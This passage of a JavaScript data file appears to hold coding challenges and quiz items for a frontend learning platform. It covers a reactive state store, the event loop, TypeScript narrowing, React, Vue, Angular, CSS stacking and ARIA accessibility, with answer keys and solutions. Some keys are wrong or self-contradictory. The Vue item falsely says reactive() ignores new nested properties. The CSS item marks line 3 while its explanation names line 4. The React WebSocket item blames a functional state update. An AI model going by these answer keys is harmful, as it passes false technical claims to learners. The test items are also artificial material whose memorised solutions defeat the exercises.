    solutionCode:'function runConcurrent(tasks, limit) { return new Promise(function(resolve, reject) { var results = []; var completed = 0; var index = 0; var rejected = false; if (tasks.length === 0) { resolve([]); return; } function runNext() { if (rejected) return; if (completed === tasks.length) { resolve(results); return; } while (index < tasks.length && (index - completed) < limit) { (function(i) { var task = tasks[i]; index++; task().then(function(res) { results[i] = res; completed++; runNext(); }).catch(function(err) { rejected = true; reject(err); }); })(index); } } runNext(); }); }',
    explanation:'This concurrency runner limits active promises by tracking index vs completed counts, recursively kicking off subsequent tasks as previous ones resolve.'
  },
  {
    id:'exam-frontend-05', track:'foundation-exam', type:'code', difficulty:'hard', concepts:['state-management','pub-sub','store'],
    title:'Reactive State Store',
    whyMatters:'All modern frontend frameworks (React, Vue, Zustand) rely on the publish-subscribe pattern to update the UI when state changes. Building one from scratch tests object reference management and subscription cleanup.',
    prompt:'Write a function createStateStore(initialState) that creates a reactive state store.\n\nRequirements:\n1. It stores a state object initially set to a shallow copy of `initialState`.\n2. `getState()` returns a shallow copy of the current state.\n3. `setState(newState)` merges `newState` (shallow merge) into the current state and notifies all active subscribers by calling them with the updated state.\n4. `subscribe(callback)` registers a callback function. Returns an unsubscribe function. When the unsubscribe function is called, the callback must be removed from the subscribers list.',
    functionSignature:'function createStateStore(initialState)',
    starterCode:'function createStateStore(initialState) {\n  // Your code here\n}',
    testCases:[
      {
        input:[{ count: 1 }],
        expected:true,
        runCode:'const store = createStateStore({ count: 1 }); let val = 0; const unsub = store.subscribe(state => val = state.count); store.setState({ count: 5 }); return val === 5 && store.getState().count === 5;'
      },
      {
        input:[{ count: 1 }],
        expected:true,
        runCode:'const store = createStateStore({ count: 1 }); let val = 0; const unsub = store.subscribe(state => val = state.count); unsub(); store.setState({ count: 10 }); return val === 0 && store.getState().count === 10;'
      }
    ],
    hints:[
      'Maintain an array of subscriber callback functions.',
      'In setState, use Object.assign or spread operator to merge: this.state = { ...this.state, ...newState }.',
      'In subscribe, push the callback to the array, and return a function that filters it out.'
    ],
    solutionCode:'function createStateStore(initialState) { var state = Object.assign({}, initialState); var listeners = []; return { getState: function() { return Object.assign({}, state); }, setState: function(newState) { state = Object.assign({}, state, newState); var stateCopy = Object.assign({}, state); listeners.forEach(function(l) { l(stateCopy); }); }, subscribe: function(callback) { listeners.push(callback); return function() { listeners = listeners.filter(function(l) { return l !== callback; }); }; } }; }',
    explanation:'The createStateStore function holds a local state variable and a list of callbacks. setState merges new keys and invokes all callbacks with the fresh state copy. subscribe returns a closure that removes the callback from the list.'
  },

  /* ============ FOUNDATION EXAM POOL — MOVED TO CORRESPONDING TRACKS ============ */
  {
    id:'exam-pool-01', track:'jscore', type:'mcq', difficulty:'hard', concepts:['event-loop','async','promises','microtask'],
    title:'Event loop microtask ordering',
    whyMatters:'Misunderstanding the microtask queue causes subtle async bugs that are nearly impossible to reproduce in testing. This exact ordering caused a payment processing bug that double-charged users.',
    prompt:'What is the output of: console.log("1"); setTimeout(() => console.log("2"), 0); Promise.resolve().then(() => console.log("3")); console.log("4");',
    options:[
      { text:'1, 4, 3, 2', correct:true },
      { text:'1, 4, 2, 3', correct:false },
      { text:'1, 2, 3, 4', correct:false },
      { text:'1, 3, 4, 2', correct:false }
    ],
    hints:[
      'Synchronous code runs first (1, 4). Then microtasks (Promise.then) run before macrotasks (setTimeout).',
      'The event loop prioritizes: sync → microtask queue → macrotask queue.'
    ],
    explanation:'Synchronous console.log calls execute first (1, 4). The event loop then drains the microtask queue (Promise.then → 3) before handling the macrotask queue (setTimeout → 2). Output: 1, 4, 3, 2. This is critical to understand for any async code where ordering matters.'
  },
  {
    id:'exam-pool-02', track:'ts', type:'mcq', difficulty:'hard', concepts:['typescript','narrowing','unknown','type-guards'],
    title:'TypeScript unknown narrowing trap',
    whyMatters:'Using `any` when you should use `unknown` is the most common TypeScript mistake. It disables type checking completely.',
    prompt:'You receive data from an API: `const data: unknown = await response.json();`. You want to safely access `data.name`. What is the correct approach?',
    options:[
      { text:'if (typeof data === "object" && data !== null && "name" in data) { data.name }', correct:true },
      { text:'const name = data.name;', correct:false },
      { text:'if (data.name) { ... }', correct:false },
      { text:'const name = (data as any).name;', correct:false }
    ],
    hints:[
      '`unknown` requires type narrowing before access. `typeof`, null check, and `in` operator are all needed.',
      '`data.name` directly on unknown is a compile error. You must narrow the type first.'
    ],
    explanation:'`unknown` is type-safe: you can\'t access properties without narrowing. The correct pattern: check typeof is "object", check it\'s not null (typeof null === "object"), then use the `in` operator to safely check for the property. Using `as any` defeats the purpose of unknown entirely.'
  },
  {
    id:'exam-pool-03', track:'react', type:'spot', difficulty:'hard', concepts:['react','useEffect','stale-closure','cleanup'],
    title:'React effect cleanup gotcha',
    whyMatters:'Missing or incorrect effect cleanup causes memory leaks, stale state reads, and race conditions in every React app that fetches data or subscribes to events.',
    prompt:'This React component subscribes to a WebSocket but has a subtle bug. Click the line that causes the issue.',
    code:[
      'function LiveFeed() {',
      '  const [messages, setMessages] = useState([]);',
      '  useEffect(() => {',
      '    const ws = new WebSocket("wss://api.example.com");',
      '    ws.onmessage = (e) => {',
      '      setMessages(prev => [...prev, e.data]);',
      '    };',
      '    return () => ws.close();',
      '  }, []);',
      '}'
    ],
    answerLine:6,
    hints:[
      'Look at the cleanup function. Is there anything happening in the background that isn\'t being cleaned up?',
      'The WebSocket is closed, but what about the onmessage handler? Could it still fire?'
    ],
    explanation:'The cleanup function closes the WebSocket (line 8) which is correct. However, the `onmessage` handler (line 6) references `setMessages` from the closure. In Strict Mode or rapid remounts, stale closures can form. The fix is also cleaning up: `ws.onmessage = null; return () => { ws.onmessage = null; ws.close(); };`. This ensures no stale message handler fires after unmount.'
  },
  {
    id:'exam-pool-04', track:'vue', type:'mcq', difficulty:'hard', concepts:['vue','reactivity','ref','reactive'],
    title:'Vue reactivity proxy trap',
    whyMatters:'Vue 3\'s reactivity system uses Proxies, which don\'t track property addition or deletion unless using specific APIs. This causes silent UI staleness.',
    prompt:'In Vue 3 Composition API, you have `const state = reactive({ items: {}});`. Later, `state.items.newKey = "value"`. The UI doesn\'t update. Why?',
    options:[
      { text:'reactive() does not track new property additions to nested objects by default — use `state.items = { ...state.items, newKey: "value" }` or use ref() instead', correct:true },
      { text:'You must use `this.$set()` in Vue 3 (same as Vue 2)', correct:false },
      { text:'reactive() only tracks properties declared in the initial object — anything added later is ignored', correct:false },
      { text:'You forgot to import `reactive` from vue', correct:false }
    ],
    hints:[
      'Vue 3\'s reactive uses Proxy which tracks property ACCESS, but new keys on nested objects require reassignment.',
      'The Proxy wraps the top-level object but not newly added nested properties.'
    ],
    explanation:'In Vue 3, `reactive()` creates a deeply reactive Proxy. However, adding a NEW property to a nested object (`state.items.newKey`) doesn\'t trigger reactivity because the Proxy tracks existing keys via get/set traps. Fix: replace the entire object `state.items = { ...state.items, newKey: "value" }` or use `ref()` for simple values (ref unwraps to `.value` and is more predictable with deep watching).'
  },
  {
    id:'exam-pool-05', track:'angular', type:'mcq', difficulty:'hard', concepts:['angular','change-detection','OnPush','immutability'],
    title:'Angular OnPush change detection gotcha',
    whyMatters:'Angular apps using OnPush strategy fail to update when data mutates instead of replacing. This is the #1 performance bug in Angular enterprise apps.',
    prompt:'An Angular component has `changeDetection: ChangeDetectionStrategy.OnPush` and receives an `@Input() items: string[]`. The parent pushes to the array: `this.items.push("new")`. Why doesn\'t the child re-render?',
    options:[
      { text:'OnPush only checks reference equality — `push()` mutates the array without changing the reference. Use `this.items = [...this.items, "new"]` instead', correct:true },
      { text:'OnPush disables all change detection for that component tree', correct:false },
      { text:'Angular\'s zone.js should catch array mutations automatically', correct:false },
      { text:'You need to call `ChangeDetectorRef.markForCheck()` before pushing', correct:false }
    ],
    hints:[
      'OnPush means "only check this component when its inputs change reference or an event fires."',
      'Array.push() modifies the existing array — the reference to the array object stays the same.'
    ],
    explanation:'OnPush checks input references. `push()` mutates the existing array — same reference, so Angular sees no change. Fix: create a new array reference: `this.items = [...this.items, "new"]`. `markForCheck()` would work but is a workaround, not the fix — immutability is the correct pattern with OnPush.'
  },
  {
    id:'exam-pool-06', track:'css', type:'spot', difficulty:'hard', concepts:['css','stacking-context','z-index'],
    title:'CSS stacking context gotcha',
    whyMatters:'z-index doesn\'t work globally — it works within stacking contexts. Developers spend hours debugging why z-index: 999999 doesn\'t bring an element to the front.',
    prompt:'A modal has `z-index: 9999` but renders BEHIND a sidebar. Click the line that creates a new stacking context that traps the modal.',
    code:[
      '.sidebar {',
      '  position: relative;',
      '  z-index: 1;',
      '  transform: translateX(0);',
      '}',
      '.modal {',
      '  position: fixed;',
      '  z-index: 9999;',
      '}'
    ],
    answerLine:3,
    hints:[
      'What CSS property on line 4 creates a new stacking context?',
      'transform, opacity < 1, filter, and will-change all create new stacking contexts.'
    ],
    explanation:'Line 4: `transform: translateX(0)` creates a new stacking context for `.sidebar` even though it has no visible transform effect. Elements inside `.sidebar`\'s stacking context are z-ordered relative to each other, not to elements outside it. The modal with z-index: 9999 is outside the sidebar\'s context, but the sidebar\'s OWN z-index (1) places ITS ENTIRE stacking context above the modal\'s parent context. Remove the unnecessary transform or adjust the DOM tree to avoid stacking context nesting issues.'
  },
  {
    id:'exam-pool-07', track:'css-anim', type:'mcq', difficulty:'hard', concepts:['css-animations','performance','compositing','will-change'],
    title:'CSS animation performance gotcha',
    whyMatters:'Animating the wrong property causes janky 60fps drops that ruin UX. The browser has to recalculate layout on every frame.',
    prompt:'You want to animate a card sliding in from the left. Which approach is most performant?',
    options:[
      { text:'transform: translateX(-100%) to translateX(0) — only triggers compositing', correct:true },
      { text:'left: -100% to left: 0 — triggers layout on every frame', correct:false },
      { text:'margin-left: -100% to margin-left: 0 — triggers layout on every frame', correct:false },
      { text:'All approaches have identical performance', correct:false }
    ],
    hints:[
      'The browser rendering pipeline: JS → Style → Layout → Paint → Composite. Which property skips Layout and Paint?',
      'transform and opacity are the only properties that only trigger the Composite step.'
    ],
    explanation:'`transform` (specifically `translateX`) only triggers compositing — no layout recalc, no paint. The browser can offload this to the GPU. Animating `left` or `margin-left` forces the browser to recalculate the layout of the element AND all its descendants on every frame, causing layout thrashing and dropped frames.'
  },
  {
    id:'exam-pool-08', track:'react', type:'fix', difficulty:'hard', concepts:['react','state','key','reconciliation'],
    title:'React key reconciliation bug',
    whyMatters:'Incorrect or missing keys cause React to misidentify components, leading to lost state, wrong animations, and data corruption in lists.',
    prompt:'This todo list reorders items by priority. After reorder, the input state gets mixed up between items. Pick the correct fix.',
    code:[
      'function TodoList({ todos }) {',
      '  return todos.map((todo, index) => (',
      '    <TodoItem key={index} todo={todo} />',
      '  ));',
      '}'
    ],
    options:[
      { text:'Use the todo\'s unique id as the key instead of the array index: `key={todo.id}`', correct:true },
      { text:'Remove the key prop entirely', correct:false },
      { text:'Use `key={Math.random()}` to force re-render', correct:false },
      { text:'Add `shouldComponentUpdate` to prevent re-renders', correct:false }
    ],
    hints:[
      'Array index as key is fine for STATIC lists. But when items reorder, the index doesn\'t move with the item.',
      'React uses keys to identify which items changed, moved, or were added/removed.'
    ],
    solutionCode:'function TodoList({ todos }) {\n  return todos.map((todo) => (\n    <TodoItem key={todo.id} todo={todo} />\n  ));\n}',
    explanation:'Using array index as key (`key={index}`) means the key stays with the position, not the item. When todos reorder, React sees the same keys in new positions and thinks items were just moved — but the DOM and state (e.g., input cursor position) stay with the key. Using `todo.id` ensures each item is uniquely identified, so React correctly moves the DOM node and preserves per-item state.'
  },
  {
    id:'exam-pool-09', track:'ui-ux', type:'mcq', difficulty:'hard', concepts:['ui-ux','accessibility','aria','wcag'],
    title:'Dynamic content announcement gotcha',
    whyMatters:'Screen reader users cannot see toasts, loading spinners, or status updates that appear dynamically. Without ARIA live regions, these updates are invisible to assistive technology.',
    prompt:'Your app shows a toast notification "Order placed successfully!" when a user completes checkout. The toast appears and disappears after 3 seconds. Screen reader users never hear it. What is the minimal fix?',
    options:[
      { text:'Add `role="status"` and `aria-live="polite"` to the toast container, ensuring it exists in the DOM before content is injected', correct:true },
      { text:'Add `tabindex="0"` to the toast so it becomes focusable', correct:false },
      { text:'Move focus to the toast element with .focus() when it appears', correct:false },
      { text:'Add `aria-label="Order placed successfully!"` to the toast', correct:false }
    ],
    hints:[
      'The problem is that dynamically appearing content is NOT announced. Which ARIA attribute makes dynamic content announcements?',
      '`aria-live="polite"` tells screen readers to announce changes in that region.'
    ],
    explanation:'`role="status"` (which implies `aria-live="polite"`) tells assistive technology to announce content changes in that region without interrupting the current task. The container must exist in the DOM BEFORE content is injected — if the container is created and populated in the same tick, the announcement may not fire. `tabindex` and `.focus()` would disrupt the user\'s current position unnecessarily.'
  },
  {
    id:'exam-pool-11', track:'html', type:'spot', difficulty:'hard', concepts:['html','accessibility','aria','semantics'],
    title:'Accordion interaction model bug',
    whyMatters:'Custom accordion components are everywhere, but most violate the WAI-ARIA accordion pattern. Screen reader users navigate by heading structure and don\'t hear dynamic expansions.',
    prompt:'This accordion button expands/collapses content visually, but screen reader users are confused. Click the line with the most critical accessibility issue.',
    code:[
      '<div class="accordion">',
      '  <div class="accordion-header" onclick="togglePanel()">Settings</div>',
      '  <div class="accordion-panel" id="settings-panel">...</div>',
      '</div>'
    ],
    answerLine:1,
    hints:[
      'Is the accordion header keyboard-focusable? What ARIA attributes communicate its state?',
      'A <div> with onclick is not announced, not focusable, and not keyboard-operable.',
      'The WAI-ARIA accordion pattern requires: button role, aria-expanded, aria-controls.'
    ],
    explanation:'Line 1 uses `<div>` for the accordion header. This is not focusable, not keyboard-interactive, and not announced by screen readers. The WAI-ARIA accordion pattern requires: a `<button>` element (or `role="button"` with `tabindex="0"`), `aria-expanded` to communicate current state, `aria-controls="settings-panel"` to associate the button with its panel, and the panel needs `role="region"` with `aria-labelledby` pointing to the button. Without these, keyboard and screen reader users cannot interact with the accordion.'
  }
]

// Hands-on frontend exercises come first in their tracks (beginner level), before the quizzes.
CHALLENGES.unshift(...FRONTEND_CHALLENGES);
CHALLENGES.push(...SOLO, ...AI_WORK, ...FRONTEND_PRO, ...WEB_PLUS, ...CRAFT_PLUS, ...PHP_EXERCISES, ...GO_EXERCISES, ...CSHARP_EXERCISES, ...RUBY_EXERCISES, ...KOTLIN_EXERCISES, ...SWIFT_EXERCISES, ...RUST_EXERCISES);
// The chapter exercises of the Node.js and SQL lessons come before the older quizzes.
CHALLENGES.splice(CHALLENGES.findIndex(c => c.track === 'node'), 0, ...NODE_EXERCISES);
CHALLENGES.splice(CHALLENGES.findIndex(c => c.track === 'sql'), 0, ...SQL_EXERCISES);
